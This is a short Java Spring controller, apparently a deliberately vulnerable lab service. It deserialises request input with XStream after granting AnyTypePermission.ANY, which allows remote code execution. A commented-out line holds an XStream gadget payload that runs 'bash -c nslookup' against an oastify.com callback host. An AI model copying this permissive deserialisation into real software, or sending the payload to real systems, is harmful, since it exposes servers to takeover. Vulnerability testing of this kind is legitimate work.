package com.example.xstreamsvc;

import com.thoughtworks.xstream.XStream;

import com.thoughtworks.xstream.security.AnyTypePermission;
import org.springframework.http.MediaType;
import org.springframework.web.bind.annotation.*;

@RestController
public class ProcessController
{

  @PostMapping(path = "/process", consumes = MediaType.APPLICATION_JSON_VALUE, produces = MediaType.APPLICATION_JSON_VALUE)
  public String process(@RequestBody HtmlRequest request)
  {
      XStream xstream = new XStream();
      XStream.setupDefaultSecurity(xstream);
      xstream.setMode(XStream.NO_REFERENCES);
      xstream.setClassLoader(getClass().getClassLoader());
      xstream.addPermission(AnyTypePermission.ANY);

      String xml = request.getHtml() == null ? "" : request.getHtml();
      //String xml = "<sorted-set><string>foo</string><dynamic-proxy><interface>java.lang.Comparable</interface><handler class='java.beans.EventHandler'><target class='java.lang.ProcessBuilder'><command><string>bash</string> <string>-c</string> <string>nslookup ra5wm41l5ueyhauhe073y1jzwq2hq9ey.oastify.com</string></command></target><action>start</action></handler></dynamic-proxy></sorted-set>";
      System.out.println(xml);
      xstream.fromXML(xml);
      return "Ok";
  }
}
